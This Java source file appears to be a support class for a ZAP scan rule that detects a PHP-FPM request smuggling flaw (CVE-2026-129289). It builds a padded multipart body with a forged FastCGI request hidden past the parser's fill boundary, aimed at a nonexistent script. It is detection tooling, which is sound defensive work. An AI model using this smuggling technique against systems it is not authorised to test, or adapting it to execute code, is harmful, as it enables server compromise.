/*
 * CrimsonRules - Additional Active Scan Rules for ZAP.
 *
 * Renico Koen / Crimson Wall / 2026
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package com.crimsonwall.crimsonrules.support;

import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.util.Locale;
import java.util.Map;

/**
 * Payload builders and match helpers for CVE-2026-129289 (PHP-FPM request smuggling through an
 * unread request body). The forged FastCGI request points at a random path that does not exist and
 * carries no PHP_VALUE or PHP_ADMIN_VALUE. It never executes PHP code.
 */
public final class PhpFpmSmuggleSupport {

    /** The multipart parser reads its body in this many bytes per fill. */
    public static final int FILL_UNIT = 5120;

    /** The request id that nginx uses for the single request on a FastCGI connection. */
    public static final int REQUEST_ID = 1;

    /** The PHP-FPM answer for a SCRIPT_FILENAME that does not exist. */
    public static final String FILE_NOT_FOUND = "File not found.";

    private static final int FCGI_VERSION = 1;
    private static final int FCGI_BEGIN_REQUEST = 1;
    private static final int FCGI_PARAMS = 4;
    private static final int FCGI_STDIN = 5;
    private static final int FCGI_RESPONDER = 1;
    private static final int FCGI_KEEP_CONN = 1;

    private PhpFpmSmuggleSupport() {}

    /** A boundary that does not occur in the forged bytes in practice. */
    public static String randomBoundary() {
        return "----crimsonfpm" + Support.randomString(20);
    }

    /**
     * The random path of a script that does not exist. It ends in .php to pass FPM's extension
     * check.
     */
    public static String randomScriptPath() {
        return "/nonexistent-crimson-fpm-" + Support.randomString(16) + ".php";
    }

    /**
     * Builds the poisoned multipart body. The first part has a Content-Disposition header without
     * name or filename, so the multipart parser stops after the first {@link #FILL_UNIT} bytes. The
     * forged FastCGI request begins at that offset.
     */
    public static byte[] poisonedBody(String boundary, String scriptPath) {
        byte[] prefix =
                ("--" + boundary + "\r\nContent-Disposition: form-data\r\n\r\n")
                        .getBytes(StandardCharsets.ISO_8859_1);
        if (prefix.length > FILL_UNIT) {
            throw new IllegalArgumentException("The multipart boundary is too long");
        }
        byte[] forged = forgedRequest(REQUEST_ID, scriptPath);
        byte[] body = new byte[FILL_UNIT + forged.length];
        System.arraycopy(prefix, 0, body, 0, prefix.length);
        for (int i = prefix.length; i < FILL_UNIT; i++) {
            body[i] = 'J';
        }
        System.arraycopy(forged, 0, body, FILL_UNIT, forged.length);
        return body;
    }

    /**
     * Builds the control body. It is a well-formed multipart body that holds the same bytes as a
     * file value, so PHP reads and consumes the whole body. The forged bytes must not be parsed as
     * a new request.
     */
    public static byte[] controlBody(String boundary, String scriptPath) {
        byte[] prefix =
                ("--"
                                + boundary
                                + "\r\nContent-Disposition: form-data; name=\"f\"; filename=\"crimson.bin\"\r\n"
                                + "Content-Type: application/octet-stream\r\n\r\n")
                        .getBytes(StandardCharsets.ISO_8859_1);
        byte[] forged = forgedRequest(REQUEST_ID, scriptPath);
        byte[] closing = ("\r\n--" + boundary + "--\r\n").getBytes(StandardCharsets.ISO_8859_1);
        ByteArrayOutputStream out =
                new ByteArrayOutputStream(prefix.length + forged.length + closing.length);
        out.writeBytes(prefix);
        out.writeBytes(forged);
        out.writeBytes(closing);
        return out.toByteArray();
    }

    /** Builds one harmless FastCGI request that asks for a script that does not exist. */
    public static byte[] forgedRequest(int requestId, String scriptPath) {
        ByteArrayOutputStream params = new ByteArrayOutputStream();
        writeNameValue(params, "GATEWAY_INTERFACE", "FastCGI/1.0");
        writeNameValue(params, "REQUEST_METHOD", "GET");
        writeNameValue(params, "SCRIPT_FILENAME", scriptPath);
        writeNameValue(params, "SCRIPT_NAME", scriptPath);
        writeNameValue(params, "REQUEST_URI", scriptPath);
        writeNameValue(params, "SERVER_PROTOCOL", "HTTP/1.1");
        writeNameValue(params, "REMOTE_ADDR", "127.0.0.1");
        writeNameValue(params, "CONTENT_LENGTH", "0");
        byte[] begin = new byte[8];
        begin[0] = (byte) (FCGI_RESPONDER >> 8);
        begin[1] = (byte) FCGI_RESPONDER;
        begin[2] = (byte) FCGI_KEEP_CONN;
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.writeBytes(record(FCGI_BEGIN_REQUEST, begin, requestId));
        out.writeBytes(record(FCGI_PARAMS, params.toByteArray(), requestId));
        out.writeBytes(record(FCGI_PARAMS, new byte[0], requestId));
        out.writeBytes(record(FCGI_STDIN, new byte[0], requestId));
        out.writeBytes(record(FCGI_STDIN, new byte[0], requestId));
        return out.toByteArray();
    }

    private static byte[] record(int type, byte[] content, int requestId) {
        if (content.length > 0xFFFF) {
            throw new IllegalArgumentException("FastCGI record is too long");
        }
        byte[] out = new byte[8 + content.length];
        out[0] = (byte) FCGI_VERSION;
        out[1] = (byte) type;
        out[2] = (byte) (requestId >> 8);
        out[3] = (byte) requestId;
        out[4] = (byte) (content.length >> 8);
        out[5] = (byte) content.length;
        out[6] = 0;
        out[7] = 0;
        System.arraycopy(content, 0, out, 8, content.length);
        return out;
    }

    private static void writeNameValue(ByteArrayOutputStream out, String name, String value) {
        byte[] nameBytes = name.getBytes(StandardCharsets.ISO_8859_1);
        byte[] valueBytes = value.getBytes(StandardCharsets.ISO_8859_1);
        writeLength(out, nameBytes.length);
        writeLength(out, valueBytes.length);
        out.writeBytes(nameBytes);
        out.writeBytes(valueBytes);
    }

    private static void writeLength(ByteArrayOutputStream out, int length) {
        if (length < 128) {
            out.write(length);
        } else {
            int value = length | 0x80000000;
            out.write((value >>> 24) & 0xFF);
            out.write((value >>> 16) & 0xFF);
            out.write((value >>> 8) & 0xFF);
            out.write(value & 0xFF);
        }
    }

    /**
     * Builds a raw HTTP/1.1 request. The values come from the rule and the base request, so control
     * characters are refused to keep request framing intact.
     */
    public static byte[] httpRequest(
            String method,
            String target,
            String hostHeader,
            Map<String, String> headers,
            byte[] body) {
        if (method == null || !method.matches("[A-Z]+")) {
            throw new IllegalArgumentException("Bad method");
        }
        if (target == null || target.isEmpty() || !printable(target)) {
            throw new IllegalArgumentException("Bad request target");
        }
        if (hostHeader == null || hostHeader.isEmpty() || !printable(hostHeader)) {
            throw new IllegalArgumentException("Bad Host header");
        }
        StringBuilder head =
                new StringBuilder()
                        .append(method)
                        .append(' ')
                        .append(target)
                        .append(" HTTP/1.1\r\n")
                        .append("Host: ")
                        .append(hostHeader)
                        .append("\r\n")
                        .append("Connection: keep-alive\r\n")
                        .append("Accept-Encoding: identity\r\n");
        if (headers != null) {
            for (Map.Entry<String, String> entry : headers.entrySet()) {
                String name = entry.getKey();
                String value = entry.getValue();
                if (name == null
                        || value == null
                        || !name.matches("[A-Za-z0-9-]+")
                        || !headerValue(value)) {
                    throw new IllegalArgumentException("Bad header");
                }
                head.append(name).append(": ").append(value).append("\r\n");
            }
        }
        if (body != null) {
            head.append("Content-Length: ").append(body.length).append("\r\n");
        }
        head.append("\r\n");
        byte[] headBytes = head.toString().getBytes(StandardCharsets.ISO_8859_1);
        if (body == null || body.length == 0) {
            return headBytes;
        }
        byte[] out = new byte[headBytes.length + body.length];
        System.arraycopy(headBytes, 0, out, 0, headBytes.length);
        System.arraycopy(body, 0, out, headBytes.length, body.length);
        return out;
    }

    private static boolean printable(String value) {
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            if (c <= 0x20 || c == 0x7F) {
                return false;
            }
        }
        return true;
    }

    // A header value may hold spaces and tabs, but no line breaks or other controls.
    private static boolean headerValue(String value) {
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            if (c != '\t' && (c < 0x20 || c == 0x7F)) {
                return false;
            }
        }
        return true;
    }

    /** True when the response is PHP-FPM's answer for a SCRIPT_FILENAME that does not exist. */
    public static boolean isForgedResponse(RawHttpProbe.Response response) {
        if (response == null || response.status() != 404) {
            return false;
        }
        return response.bodyText().toLowerCase(Locale.ROOT).contains("file not found.");
    }

    /** A baseline response that can be told apart from the forged answer. */
    public static boolean isUsableBaseline(RawHttpProbe.Response response) {
        return response != null
                && response.status() > 0
                && response.status() < 500
                && !isForgedResponse(response);
    }

    /** Joins two byte arrays. */
    public static byte[] concat(byte[] first, byte[] second) {
        byte[] out = new byte[first.length + second.length];
        System.arraycopy(first, 0, out, 0, first.length);
        System.arraycopy(second, 0, out, first.length, second.length);
        return out;
    }

    /** True when the ASCII form of the text occurs in the bytes. */
    public static boolean containsAscii(byte[] data, String text) {
        if (data == null || text == null) {
            return false;
        }
        byte[] needle = text.getBytes(StandardCharsets.ISO_8859_1);
        outer:
        for (int i = 0; i + needle.length <= data.length; i++) {
            for (int j = 0; j < needle.length; j++) {
                if (data[i + j] != needle[j]) {
                    continue outer;
                }
            }
            return true;
        }
        return false;
    }
}
